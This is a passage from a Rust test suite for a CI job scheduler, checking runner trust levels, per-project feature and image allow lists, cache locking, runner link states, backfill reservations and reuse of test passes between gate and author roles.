// enabled for, on a `mine` runner only; the same enabling on `my-cloud` or `shared` offers nothing
#[test]
fn a_feature_is_offered_only_when_enabled_on_a_mine_runner() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let (_d, q) = feature_queue(b, &["podman", "gpu"], &["render"], "drgnx");
            assert_eq!(placed(&q, 100), None, "nothing enabled");
            enable(&q, &[(Feature::Render, "drgnx")]);
            for trust in [RunnerTrust::MyCloud, RunnerTrust::Shared] {
                q.set_runner_on_owner("r1", trust, Accept::All);
                assert_eq!(placed(&q, 101), None, "{trust:?}");
            }
            q.set_runner_on_owner("r1", RunnerTrust::Mine, Accept::All);
            assert_eq!(placed(&q, 102).as_deref(), Some("r1"));
        })
    })
    .unwrap();
}

// [D] pure: an opt-in for one project does not reach a job of another (the waiting reason is `features`)
#[test]
fn an_opt_in_for_one_project_refuses_another() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let (_d, q) = feature_queue(b, &["podman", "gpu"], &["render"], "b");
            enable(&q, &[(Feature::Render, "a")]);
            assert_eq!(placed(&q, 100), None);
            enable(&q, &[(Feature::Render, "a"), (Feature::Render, "b")]);
            assert_eq!(placed(&q, 101).as_deref(), Some("r1"));
        })
    })
    .unwrap();
}

// [D] pure: `kvm` on a `my-cloud` runner (a `shared` one takes no private job at all) needs the hub's opt-in and the runner's own, both naming the job's project
#[test]
fn kvm_on_a_shared_runner_needs_both_opt_ins() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            // the hub's opt-in only
            let (_d, q) = feature_queue(b, &["podman", "kvm"], &["kvm"], "drgnx");
            q.set_runner_on_owner("r1", RunnerTrust::MyCloud, Accept::All);
            enable(&q, &[(Feature::Kvm, "drgnx")]);
            assert_eq!(placed(&q, 100), None, "hub only");
            // the runner's only
            let (_d, q) = feature_queue(b, &["podman", "kvm", "kvm-for:drgnx"], &["kvm"], "drgnx");
            q.set_runner_on_owner("r1", RunnerTrust::MyCloud, Accept::All);
            assert_eq!(placed(&q, 100), None, "runner only");
            // the runner's names another project
            let (_d, q) = feature_queue(b, &["podman", "kvm", "kvm-for:other"], &["kvm"], "drgnx");
            q.set_runner_on_owner("r1", RunnerTrust::MyCloud, Accept::All);
            enable(&q, &[(Feature::Kvm, "drgnx")]);
            assert_eq!(
                placed(&q, 100),
                None,
                "the runner's opt-in is for another project"
            );
            // both
            let (_d, q) = feature_queue(b, &["podman", "kvm", "kvm-for:drgnx"], &["kvm"], "drgnx");
            q.set_runner_on_owner("r1", RunnerTrust::MyCloud, Accept::All);
            enable(&q, &[(Feature::Kvm, "drgnx")]);
            assert_eq!(placed(&q, 100).as_deref(), Some("r1"), "both");
        })
    })
    .unwrap();
}

// [D] pure: on a `mine` runner `kvm` is a probe fact, offered to any project with nothing enabled
#[test]
fn kvm_on_a_mine_runner_is_a_probe_fact() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let (_d, q) = feature_queue(b, &["podman", "kvm"], &["kvm"], "anything");
            assert_eq!(placed(&q, 100).as_deref(), Some("r1"));
        })
    })
    .unwrap();
}

// [D] pure: a job that needs `udmabuf` is not placed on a runner whose probe found the device until the user
// enables it for the job's project
#[test]
fn a_job_needing_an_unoffered_feature_waits_as_features() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let (_d, q) = feature_queue(b, &["podman", "udmabuf"], &["udmabuf"], "drgnx");
            assert_eq!(placed(&q, 100), None);
            enable(&q, &[(Feature::Udmabuf, "drgnx")]);
            assert_eq!(placed(&q, 101).as_deref(), Some("r1"));
        })
    })
    .unwrap();
}

// [D] pure: a job that pulls an image digest its project has not allowed waits `not allowed` with the command that
// allows it; allowing it (or its index) places it; another project's list does not help
#[test]
fn an_image_not_on_the_list_waits_not_allowed_with_a_card() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            let (plat, idx) = (
                format!("sha256:{}", "c".repeat(64)),
                format!("sha256:{}", "d".repeat(64)),
            );
            let mut s = job("x1", Priority::P3, 64);
            s.spec.project = ProjectId::from("drgnx");
            s.spec.derived.build = Some(forseti::ArtifactBuild {
                kind: "image".into(),
                key: forseti::ArtifactKey("a".repeat(64)),
                name: "ci".into(),
                steps: vec![],
                keep: None,
                image: Some(forseti::ImageBuild {
                    containerfile: "Containerfile".into(),
                    context: ".".into(),
                    repo: "registry.example/img".into(),
                    digest: Some(plat.clone()),
                    index: Some(idx.clone()),
                    allow: vec![],
                }),
            });
            q.submit_on_owner(s, 100);
            assert_eq!(placed(&q, 100), None);
            let why = q.row_on_owner("x1").unwrap().waiting.unwrap();
            assert!(
                why.contains(&plat)
                    && why.contains(&format!("drgnx jobs allow drgnx image {plat}")),
                "{why}"
            );
            q.set_allow_on_owner(&ProjectId::from("other"), "image", &idx, true)
                .unwrap();
            assert_eq!(placed(&q, 101), None, "another project's list");
            q.set_allow_on_owner(&ProjectId::from("drgnx"), "image", &idx, true)
                .unwrap();
            assert_eq!(
                placed(&q, 102).as_deref(),
                Some("r1"),
                "the index allows its platform"
            );
        })
    })
    .unwrap();
}

// [D] pure (Task 32): a `host` stage waits `not allowed`, naming the command that allows it, until its project's
// `host` list has the stage; another project's list does not help; then only a `mine` runner takes it
#[test]
fn a_host_stage_without_the_allow_waits_not_allowed() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            let mut s = job("x1", Priority::P3, 64);
            s.spec.project = ProjectId::from("drgnx");
            s.spec.name = "bench".into();
            s.spec.derived.host = true;
            // the allow names the stage as it is now (its command and environment), not the bare name
            let value = host_value(&s.spec);
            assert!(value.starts_with("bench@"), "{value}");
            q.submit_on_owner(s, 100);
            assert_eq!(placed(&q, 100), None);
            let why = q.row_on_owner("x1").unwrap().waiting.unwrap();
            assert!(
                why.contains(&format!("drgnx jobs allow drgnx host {value}")),
                "{why}"
            );
            q.set_allow_on_owner(&ProjectId::from("drgnx"), "host", "bench", true)
                .unwrap();
            assert_eq!(placed(&q, 100), None, "a bare stage name allows nothing");
            q.set_allow_on_owner(&ProjectId::from("other"), "host", &value, true)
                .unwrap();
            assert_eq!(placed(&q, 101), None, "another project's list");
            q.set_allow_on_owner(&ProjectId::from("drgnx"), "host", &value, true)
                .unwrap();
            q.set_runner_on_owner("r1", RunnerTrust::MyCloud, Accept::All);
            assert_eq!(placed(&q, 102), None, "not a `mine` runner");
            let why = q.row_on_owner("x1").unwrap().waiting.unwrap();
            assert!(why.contains("your own runners"), "{why}");
            q.set_runner_on_owner("r1", RunnerTrust::Mine, Accept::All);
            assert_eq!(placed(&q, 103).as_deref(), Some("r1"));
        })
    })
    .unwrap();
}

// [D] pure: a second job naming a `locked` cache of the same project and role waits as `state`, holding nothing,
// while the first runs; a `shared` cache and a locked cache of another role never make it wait
#[test]
fn a_locked_cache_makes_the_second_job_wait_as_state() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            let cache = |sharing| forseti::CacheSpec {
                name: "cc".into(),
                inside: "/cc".into(),
                kind: None,
                sharing,
                budget_gib: None,
                env: vec![],
                readonly_env: vec![],
                size_env: None,
                stats: None,
            };
            let with = |id: &str, sharing, role| {
                let mut s = job(id, Priority::P3, 64);
                s.spec.project = ProjectId::from("p1");
                s.spec.role = role;
                s.spec.derived.caches = vec![cache(sharing)];
                s
            };
            q.submit_on_owner(
                with("x1", forseti::Sharing::Locked, forseti::Role::Gate),
                100,
            );
            q.tick(100);
            assert!(q.row_on_owner("x1").unwrap().machine.is_some());
            q.submit_on_owner(
                with("x2", forseti::Sharing::Locked, forseti::Role::Gate),
                101,
            );
            q.submit_on_owner(
                with("x3", forseti::Sharing::Shared, forseti::Role::Gate),
                101,
            );
            q.submit_on_owner(
                with("x4", forseti::Sharing::Locked, forseti::Role::Author),
                101,
            );
            q.tick(101);
            let why = q.row_on_owner("x2").unwrap().waiting.unwrap_or_default();
            assert!(
                q.row_on_owner("x2").unwrap().machine.is_none()
                    && why.contains("cache/p1/gate/cc")
                    && why.contains("waits for job x1, which holds"),
                "{why}"
            );
            assert!(
                q.row_on_owner("x3").unwrap().machine.is_some(),
                "shared never waits"
            );
            assert!(
                q.row_on_owner("x4").unwrap().machine.is_some(),
                "another role"
            );
        })
    })
    .unwrap();
}

// [D] pure: `ptrace` is offered only by a `mine` runner whose user enabled it for the job's project; a shared or
// my-cloud runner never offers it, even if the opt-in row is there
#[test]
fn ptrace_is_offered_only_on_mine_for_its_project() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let (_d, q) = feature_queue(b, &["podman"], &["ptrace"], "drgnx");
            assert_eq!(placed(&q, 100), None, "not enabled");
            enable(&q, &[(Feature::Ptrace, "other")]);
            assert_eq!(placed(&q, 101), None, "another project's opt-in");
            enable(&q, &[(Feature::Ptrace, "drgnx")]);
            assert_eq!(placed(&q, 102).as_deref(), Some("r1"));
            for t in [RunnerTrust::MyCloud, RunnerTrust::Shared] {
                let (_d, q) = feature_queue(b, &["podman"], &["ptrace"], "drgnx");
                q.set_runner_on_owner("r1", t, Accept::All);
                enable(&q, &[(Feature::Ptrace, "drgnx")]);
                assert_eq!(placed(&q, 100), None, "{t:?}");
            }
        })
    })
    .unwrap();
}

// [D] pure: a Mac whose last `ready` said it ran on battery is `sleeping` when it goes quiet (a lid closed), not
// `unreachable`: its attempt stays detached for the grace, and the lost link is no strike
#[test]
fn a_mac_on_battery_that_goes_quiet_is_sleeping() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let (_dir, q) = mac_goes_quiet(b, true);
            let row = q.runner_on_owner("m1").unwrap();
            assert_eq!(
                (row.state.text(), row.strikes),
                ("sleeping".to_string(), 0),
                "{row:?}"
            );
            let (detached, shown) = q.core(|st| {
                let a = st.attempts.attempt("x1", 1).unwrap();
                (
                    matches!(a.state, attempts::AttemptState::Detached { .. }),
                    format!("{a:?}"),
                )
            });
            assert!(detached, "{shown}");
        })
    })
    .unwrap();
}

// [D] pure: on mains power the same silence is a lost link, as on Linux
#[test]
fn a_mac_on_mains_that_goes_quiet_is_unreachable() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let (_dir, q) = mac_goes_quiet(b, false);
            let row = q.runner_on_owner("m1").unwrap();
            assert_eq!(row.state.text(), "unreachable", "{row:?}");
        })
    })
    .unwrap();
}

// [D] pure: a runner's job gets the hosts its network grant reaches in its `start`, for its proxy there
#[test]
fn a_runner_job_gets_its_grants_hosts() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            let mut s = job("x1", Priority::P3, 64);
            s.place.net_hosts = vec!["crates.io:443".into()];
            q.submit_on_owner(s, 100);
            q.tick(100);
            let r = current(&q, "x1");
            let net_hosts = q.core(move |st| {
                let Frame::Start { net_hosts, .. } = Queue::start_frame(st, "r1", &r) else {
                    panic!("not a start");
                };
                net_hosts
            });
            assert_eq!(net_hosts, vec!["crates.io:443".to_string()]);
        })
    })
    .unwrap();
}

/// A transport whose every dial fails with its error.
struct Refusing(LinkError);

impl Transport for Refusing {
    fn open<'a>(
        &'a self,
        _: &'a super::super::RunnerCfg,
    ) -> mimir::BoxFuture<'a, Result<Channels, LinkError>> {
        Box::pin(async move { Err(self.0.clone()) })
    }
    fn round_trip<'a>(&'a self, _: &'a str) -> mimir::BoxFuture<'a, Result<Duration, LinkError>> {
        Box::pin(async move { Err(LinkError::Lost) })
    }
    fn replace_master<'a>(&'a self, _: &'a str) -> mimir::BoxFuture<'a, Result<(), LinkError>> {
        Box::pin(async move { Err(LinkError::Lost) })
    }
    fn stop<'a>(&'a self, _: &'a str) -> mimir::BoxFuture<'a, ()> {
        Box::pin(async {})
    }
}

// [D] pure (a transport that refuses): a dial refused for a changed host key, or for a login the user must do,
// puts the runner in `needs a login` with the command its card shows, and placement passes it by; a lost link on
// its own does not; the runner's next `hello` puts it back
#[test]
fn a_changed_host_key_puts_the_runner_in_needs_login() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            let cfg = super::super::RunnerCfg {
                name: "r1".into(),
                host: "r1.example".into(),
                linger: true,
                cloud: None,
                pinned: vec![],
                remote: super::super::Remote {
                    control: vec!["serve".into()],
                    bulk_in: vec!["cat".into()],
                    bulk_out: vec!["cat".into()],
                },
            };
            for e in [
                LinkError::HostKeyChanged(None),
                LinkError::NeedsLogin(Login::Passphrase),
            ] {
                hello(&q, "r1", true, 100);
                assert_eq!(
                    q.dial(&Refusing(e.clone()), &cfg, remote("r1", 600)).await,
                    Err(e.clone())
                );
                assert_eq!(
                    q.runner_on_owner("r1").unwrap().state.text(),
                    "needs a login: ssh r1.example true",
                    "{e}"
                );
            }
            q.submit_on_owner(job("x1", Priority::P3, 64), 100);
            q.tick(100);
            assert_eq!(q.row_on_owner("x1").unwrap().machine, None);
            hello(&q, "r1", true, 110);
            assert_eq!(q.runner_on_owner("r1").unwrap().state.text(), "ready");
            assert_eq!(
                q.dial(&Refusing(LinkError::Lost), &cfg, remote("r1", 600))
                    .await,
                Err(LinkError::Lost)
            );
            assert_eq!(q.runner_on_owner("r1").unwrap().state.text(), "ready");
        })
    })
    .unwrap();
}

// [D] pure (links fed by hand): the head (priority 1, 3,500 MiB) fits no machine now (r1 has 1,000 MiB free), so
// it reserves r1 from when r1's running job is expected to end (+300 s). A priority-4 job expected to take 10
// minutes would still run then, and waits for the head; one whose runs took 100 s ends first and backfills r1
#[test]
fn the_head_reserves_a_runner_and_a_short_job_backfills_it() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            add(&q, "r1", 600);
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.submit_on_owner(job("xa", Priority::P4, 3000), 100);
            q.tick(100);
            let a = current(&q, "xa");
            admitted(&q, "r1", &a, 3000, 100);
            started(&q, "r1", &a, 100);
            ready(&q, "r1", 1000, &[], &[], 400);
            let short = job("xs2", Priority::P4, 512);
            {
                let spec = short.spec.clone();
                let ran = json!({"verdict": "Pass", "wall_s": 100.0});
                q.hand(move |_, q, st| q.record_run(st, &spec, "r1", &ran, 50));
            }
            q.submit_on_owner(job("xh", Priority::P1, 3500), 400);
            // the order reads history, so xs2 (100 s) is placed before xs; xs is small enough to fit after it, so only
            // the head's room keeps it waiting
            q.submit_on_owner(job("xs", Priority::P4, 256), 400);
            q.submit_on_owner(short, 400);
            q.tick(400);
            let row = |id: &str| q.row_on_owner(id).unwrap();
            assert_eq!(row("xh").machine, None, "{:?}", row("xh"));
            assert_eq!(row("xs").machine, None, "{:?}", row("xs"));
            assert_eq!(
                row("xs").waiting.as_deref(),
                Some("local: every job slot of the machine is in use; r1: room is kept for job xh")
            );
            assert_eq!(row("xs2").machine.as_deref(), Some("r1"));
        })
    })
    .unwrap();
}

/// A runner whose control channel the test reads, and the end it would answer on (held, so its link stays up).
fn add_heard(
    q: &Arc<Queue>,
    name: &str,
) -> (
    tokio::io::Lines<tokio::io::BufReader<tokio::io::DuplexStream>>,
    tokio::io::DuplexStream,
) {
    let (hub_tx, heard) = tokio::io::duplex(1 << 20);
    let (hub_rx, answer) = tokio::io::duplex(1 << 10);
    let c = || Channel::new(Box::new(tokio::io::sink()), Box::new(tokio::io::empty()));
    let channels = Channels {
        control: Channel::new(Box::new(hub_tx), Box::new(hub_rx)),
        bulk_in: c(),
        bulk_out: c(),
    };
    prove(q, name);
    q.add_runner_on_owner(
        remote(name, 600),
        Session::start(name, channels, q.route(), q.link_events()),
    );
    (
        tokio::io::AsyncBufReadExt::lines(tokio::io::BufReader::new(heard)),
        answer,
    )
}

// [D] virtual clock (the org hub, 2026-11-28 06:21: "no hello-ok within 5s; it shows unreachable" on a link where
// one ssh call took 3 s): a `hello-ok` 8 s after the dial still settles the link before `connect` returns
#[cfg(feature = "test-hooks")]
#[test]
fn a_hello_ok_eight_seconds_after_the_dial_still_settles_the_link() {
    saman::entry(|b| {
        crate::clock::on_virtual(async {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            let (_heard, _answer) = add_heard(&q, "r1");
            let settled = crate::clock::spawn("test:settle", {
                let q = q.clone();
                async move {
                    q.settled("r1", HELLO_SETTLE).await;
                    q.runner_on_owner("r1").unwrap().state.text()
                }
            });
            let feeder = crate::clock::spawn("test:hello", {
                let q = q.clone();
                async move {
                    crate::clock::sleep(Duration::from_secs(8)).await;
                    hello(&q, "r1", true, 108);
                    ready(&q, "r1", 8000, &[], &[], 108);
                }
            });
            crate::clock::advance(Duration::from_secs(40)).await;
            feeder.await.unwrap();
            assert_eq!(settled.await.unwrap(), "ready");
        })
    })
    .unwrap();
}

/// The `head` frames RUNNER was sent up to now, as JSON: read up to a `ping` sent after them (one session sends in
/// order).
async fn heads_heard(
    q: &Queue,
    runner: &str,
    lines: &mut tokio::io::Lines<tokio::io::BufReader<tokio::io::DuplexStream>>,
    mark: u64,
) -> Vec<Value> {
    let name = runner.to_string();
    assert!(q.core(move |st| {
        st.runners[&name]
            .session
            .send(Frame::Ping { at: mark, ms: 0 })
    }));
    let mut heads = vec![];
    while let Some(line) = lines.next_line().await.unwrap() {
        let Ok(f) = serde_json::from_str::<Value>(&line) else {
            continue;
        };
        if f["t"] == "ping" && f["at"] == mark {
            return heads;
        }
        if f["t"] == "head" {
            heads.push(f);
        }
    }
    panic!("the link to {runner} ended");
}

// [D] pure (links fed by hand): the head reserved on r1 (as in the backfill row: from +300 s, needing 3,500 MiB)
// reaches r1 in a `head` frame once, so a grow there leaves it that room; a tick that changes nothing sends no
// other; once the head is placed, r1 hears `at` 0
#[test]
fn the_heads_runner_hears_its_reservation() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            let (mut heard, _answer) = add_heard(&q, "r1");
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            q.submit_on_owner(job("xa", Priority::P4, 3000), 100);
            q.tick(100);
            let a = current(&q, "xa");
            admitted(&q, "r1", &a, 3000, 100);
            started(&q, "r1", &a, 100);
            ready(&q, "r1", 1000, &[], &[], 400);
            q.submit_on_owner(job("xh", Priority::P1, 3500), 400);
            q.tick(400);
            let at = |f: &Value| f["at"].as_u64().unwrap();
            let hs = heads_heard(&q, "r1", &mut heard, 1).await;
            assert_eq!(hs.len(), 1, "{hs:?}");
            assert!(at(&hs[0]) > 400, "{hs:?}");
            assert_eq!(hs[0]["mem_mib"], 3500, "{hs:?}");
            q.tick(401);
            assert_eq!(
                heads_heard(&q, "r1", &mut heard, 2).await,
                Vec::<Value>::new()
            );
            // r1's job is gone: the head fits now and is offered there
            ready(&q, "r1", 8000, &[], &[], 402);
            q.tick(402);
            assert_eq!(q.row_on_owner("xh").unwrap().machine.as_deref(), Some("r1"));
            let hs = heads_heard(&q, "r1", &mut heard, 3).await;
            assert_eq!(hs.iter().map(at).collect::<Vec<_>>(), vec![0], "{hs:?}");
        })
    })
    .unwrap();
}

/// The `units-plan` frames RUNNER was sent up to now (read up to a `ping` sent after them), as JSON.
async fn plans_heard(
    b: &saman::Blocking,
    q: &Queue,
    runner: &str,
    lines: &mut tokio::io::Lines<tokio::io::BufReader<tokio::io::DuplexStream>>,
    mark: u64,
) -> Vec<Value> {
    // the plan is answered from the writer's read of the passes: let it come before the ping
    q.settle(b);
    let name = runner.to_string();
    assert!(q.core(move |st| {
        st.runners[&name]
            .session
            .send(Frame::Ping { at: mark, ms: 0 })
    }));
    let mut plans = vec![];
    while let Some(line) = lines.next_line().await.unwrap() {
        let Ok(f) = serde_json::from_str::<Value>(&line) else {
            continue;
        };
        if f["t"] == "ping" && f["at"] == mark {
            return plans;
        }
        if f["t"] == "units-plan" {
            plans.push(f);
        }
    }
    panic!("the link to {runner} ended");
}

/// The identity of the stage `nextest` of the unit jobs, in ROLE: x86_64, listing its units.
fn unit_stage(role: forseti::Role) -> forseti::stage::StageId {
    forseti::stage::StageId {
        project: String::new(),
        role,
        stage: "nextest".into(),
        entry_hash: "e".into(),
        toolchain: "tc".into(),
        env_stamp: "s".into(),
        arch: "x86_64".into(),
        key: forseti::stage::KeyCfg {
            lists: true,
            ..Default::default()
        },
        ..Default::default()
    }
}

/// The files of the unit jobs' tree.
fn unit_files() -> Vec<(String, String)> {
    vec![("u1/f".into(), "b1".into()), ("u2/f".into(), "b2".into())]
}

/// A job of stage `nextest` that keeps a pass per unit (`u1` and `u2`, each with one file), in ROLE.
fn unit_job_as(id: &str, role: forseti::Role) -> Submit {
    let mut s = job(id, Priority::P3, 64);
    s.spec.role = role;
    s.place.pack = Some(super::super::check::PackJob {
        stage: "nextest".into(),
        role,
        stage_id: unit_stage(role),
        tree_key: "t1".into(),
        units: Some(super::super::unitcache::UnitCache {
            list: vec!["units".into()],
            reader: "lines".into(),
            dialect: Some("args:--package={name}".into()),
            template: vec!["run".into(), ROWS.into()],
            tree_key: "t1".into(),
            files: Some(Arc::new(vec![
                ("u1/f".into(), "b1".into()),
                ("u2/f".into(), "b2".into()),
            ])),
            ..Default::default()
        }),
        ..Default::default()
    });
    s
}

/// Runs unit job ID on r1 up to its listing: the runner's `units` frame (TEXT, or ERR) and the plan it is sent.
async fn listed_plan(
    b: &saman::Blocking,
    q: &Queue,
    heard: &mut tokio::io::Lines<tokio::io::BufReader<tokio::io::DuplexStream>>,
    id: &str,
    text: &str,
    err: Option<&str>,
    mark: u64,
) -> (JobRef, Value) {
    let s = unit_job_as(id, forseti::Role::Author);
    listed_plan_of(b, q, heard, s, text, err, mark).await
}

/// [`listed_plan`] for the job S.
async fn listed_plan_of(
    b: &saman::Blocking,
    q: &Queue,
    heard: &mut tokio::io::Lines<tokio::io::BufReader<tokio::io::DuplexStream>>,
    s: Submit,
    text: &str,
    err: Option<&str>,
    mark: u64,
) -> (JobRef, Value) {
    let units = Listing { text, err };
    listed_plan_on(b, q, heard, "r1", s, units, mark).await
}

/// What a runner's `units` frame says of a listing: its TEXT, or its ERR.
#[derive(Clone, Copy)]
struct Listing<'a> {
    text: &'a str,
    err: Option<&'a str>,
}

/// [`listed_plan_of`] on runner RUNNER, which the job is placed on.
async fn listed_plan_on(
    b: &saman::Blocking,
    q: &Queue,
    heard: &mut tokio::io::Lines<tokio::io::BufReader<tokio::io::DuplexStream>>,
    runner: &str,
    s: Submit,
    Listing { text, err }: Listing<'_>,
    mark: u64,
) -> (JobRef, Value) {
    let id = s.id.clone();
    let id = id.as_str();
    q.submit_on_owner(s, 100);
    q.tick(100);
    let r = current(q, id);
    admitted(q, runner, &r, 64, 100);
    started(q, runner, &r, 100);
    let f = Frame::Units {
        r: r.clone(),
        text: text.into(),
        err: err.map(String::from),
    };
    frame(q, runner, f, 101);
    let plans = plans_heard(b, q, runner, heard, mark).await;
    assert_eq!(plans.len(), 1, "{plans:?}");
    (r, plans[0].clone())
}

fn passed(q: &Queue, r: &JobRef, rows: &[&str]) {
    passed_on(q, "r1", r, rows)
}

/// [`passed`] as runner RUNNER's `finished` frame.
fn passed_on(q: &Queue, runner: &str, r: &JobRef, rows: &[&str]) {
    let rows: Vec<Value> = rows
        .iter()
        .map(|n| json!({"name": n, "verdict": "pass"}))
        .collect();
    let result = json!({"verdict": "Pass", "wall_s": 1.0, "rows": rows});
    frame(
        q,
        runner,
        Frame::Finished {
            r: r.clone(),
            result,
        },
        110,
    );
}

/// What `jobs green` asks of the queue's store for the unit jobs' stage in ROLE at their tree: the units without a pass.
fn missing(q: &Queue, role: forseti::Role, now: u64) -> Option<Vec<String>> {
    q.core(move |st| {
        st.store
            .green(&unit_stage(role), "t1", &unit_files(), now, None)
    })
}

// [D] pure (a link fed by hand; runners rebuild, item 2): a gate's pass on a runner is in the job store, written in the
// transaction that ended the job, and `jobs green` reads it: the fixture's cause 5 (the records were an author's, green
// asked a gate's) cannot happen when the pass is the job's own. An author's pass is no gate's
#[test]
fn a_gate_runs_pass_is_in_the_store_and_green_reads_it() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            let (mut heard, _answer) = add_heard(&q, "r1");
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            let text = "u1 u1\nu2 u2\n";
            let s = unit_job_as("x1", forseti::Role::Gate);
            let (r, _) = listed_plan_of(b, &q, &mut heard, s, text, None, 1).await;
            assert_eq!(
                missing(&q, forseti::Role::Gate, 110),
                Some(vec!["u1".to_string(), "u2".to_string()]),
                "listed, not run"
            );
            passed(&q, &r, &["u1::t", "u2::t"]);
            assert_eq!(missing(&q, forseti::Role::Gate, 120), Some(vec![]));
            assert_eq!(
                missing(&q, forseti::Role::Author, 120),
                None,
                "an author asks its own stage: no job of it ran"
            );
        })
    })
    .unwrap();
}

// [D] pure (runners rebuild, item 2; the real-path row where a second gate check started new jobs): a second gate check
// at the same tree is answered by the first's gate passes, as an author's check is by an author's; a check that asks
// for a fresh run, and a timing job, are answered by no pass
#[test]
fn a_second_gate_check_at_the_same_tree_reuses_the_first_gates_passes() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            let (mut heard, _answer) = add_heard(&q, "r1");
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            let gate = unit_stage(forseti::Role::Gate);
            let s = unit_job_as("x1", forseti::Role::Gate);
            let (r, _) = listed_plan_of(b, &q, &mut heard, s, "u1 u1\nu2 u2\n", None, 1).await;
            assert_eq!(
                q.reusable_on_owner(&gate, "t1", &unit_files(), false, false),
                None,
                "listed, not run"
            );
            passed(&q, &r, &["u1::t", "u2::t"]);
            let hit = q.reusable_on_owner(&gate, "t1", &unit_files(), false, false);
            assert_eq!(
                hit.as_ref().map(|(job, _)| job.as_str()),
                Some(r.job.as_str()),
                "the gate's own job answers"
            );
            assert_eq!(
                q.reusable_on_owner(&gate, "t1", &unit_files(), true, false),
                None,
                "a fresh check runs"
            );
            assert_eq!(
                q.reusable_on_owner(&gate, "t1", &unit_files(), false, true),
                None,
                "a timing job runs"
            );
        })
    })
    .unwrap();
}

// [D] pure (same): an author's pass and a gate's pass at one tree answer their own role's check only: a gate check is
// never answered by the author's job, and an author's is never answered by the gate's
#[test]
fn an_authors_pass_is_not_reused_by_a_gate_check() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, true);
            let (mut heard, _answer) = add_heard(&q, "r1");
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            let (author, gate) = (
                unit_stage(forseti::Role::Author),
                unit_stage(forseti::Role::Gate),
            );
            let text = "u1 u1\nu2 u2\n";
            let (a, _) = listed_plan(b, &q, &mut heard, "x1", text, None, 1).await;
            passed(&q, &a, &["u1::t", "u2::t"]);
            let job = |hit: Option<(String, u64)>| hit.map(|(j, _)| j);
            assert_eq!(
                job(q.reusable_on_owner(&author, "t1", &unit_files(), false, false)),
                Some(a.job.clone()),
                "the author's check is answered"
            );
            assert_eq!(
                job(q.reusable_on_owner(&gate, "t1", &unit_files(), false, false)),
                None,
                "the author's pass is no gate's"
            );
            let s = unit_job_as("x2", forseti::Role::Gate);
            let (g, _) = listed_plan_of(b, &q, &mut heard, s, text, None, 2).await;
            passed(&q, &g, &["u1::t", "u2::t"]);
            assert_eq!(
                job(q.reusable_on_owner(&gate, "t1", &unit_files(), false, false)),
                Some(g.job.clone()),
                "the gate's check is answered by the gate's job"
            );
            assert_eq!(
                job(q.reusable_on_owner(&author, "t1", &unit_files(), false, false)),
                Some(a.job.clone()),
                "and the author's still by its own"
            );
        })
    })
    .unwrap();
}

// [D] pure (runners rebuild, items 2 and 3): a gate run on this machine turns green as a runner's does: it is placed on
// this machine's own runner, lists its units over the link and ends through the same end, so `jobs green` is 0 after it
#[test]
fn a_local_gate_run_turns_green() {
    saman::entry(|b| {
        saman::block_on_current(async move {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, false);
            let (mut heard, _answer) = add_heard(&q, LOCAL);
            hello(&q, LOCAL, true, 100);
            ready(&q, LOCAL, 8000, &[], &[], 100);
            let (r, plan) = listed_plan_on(
                b,
                &q,
                &mut heard,
                LOCAL,
                unit_job_as("x1", forseti::Role::Gate),
                Listing {
                    text: "u1 u1\nu2 u2\n",
                    err: None,
                },
                1,
            )
            .await;
            assert_eq!(
                plan["argv"],
                json!(["run", "--package=u1", "--package=u2"]),
                "{plan:?}"
            );
            assert_eq!(
                missing(&q, forseti::Role::Gate, 105),
                Some(vec!["u1".to_string(), "u2".to_string()]),
                "listed, not run"
            );
            passed_on(&q, LOCAL, &r, &["u1::t", "u2::t"]);
            assert_eq!(missing(&q, forseti::Role::Gate, 120), Some(vec![]));
        })
    })
    .unwrap();
}

// [D] pure (links fed by hand; runners rebuild, the cross-path test's pure half): the same job run on a runner and on
